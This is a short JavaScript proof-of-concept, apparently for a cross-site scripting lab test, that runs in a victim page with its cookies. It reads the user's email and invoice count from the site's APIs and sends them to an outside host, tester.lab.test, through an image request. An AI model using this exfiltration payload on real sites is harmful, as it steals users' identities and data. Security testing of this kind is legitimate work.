// p.js: the proof script. It runs inside whatever page loads it, as
// that page, with that page's cookies. It reads two facts, who you are
// and how many invoices you can see, and reports only those to the
// test site. Nothing else leaves the browser. LAB ONLY.
(async () => {
  const me = await (await fetch("/api/me")).json();
  const inv = await (await fetch("/api/invoices")).json();
  new Image().src = "https://tester.lab.test/c?" + new URLSearchParams({
    page: location.pathname, user: me.user ? me.user.email : "-",
    invoices: (inv.invoices || []).length });
})();
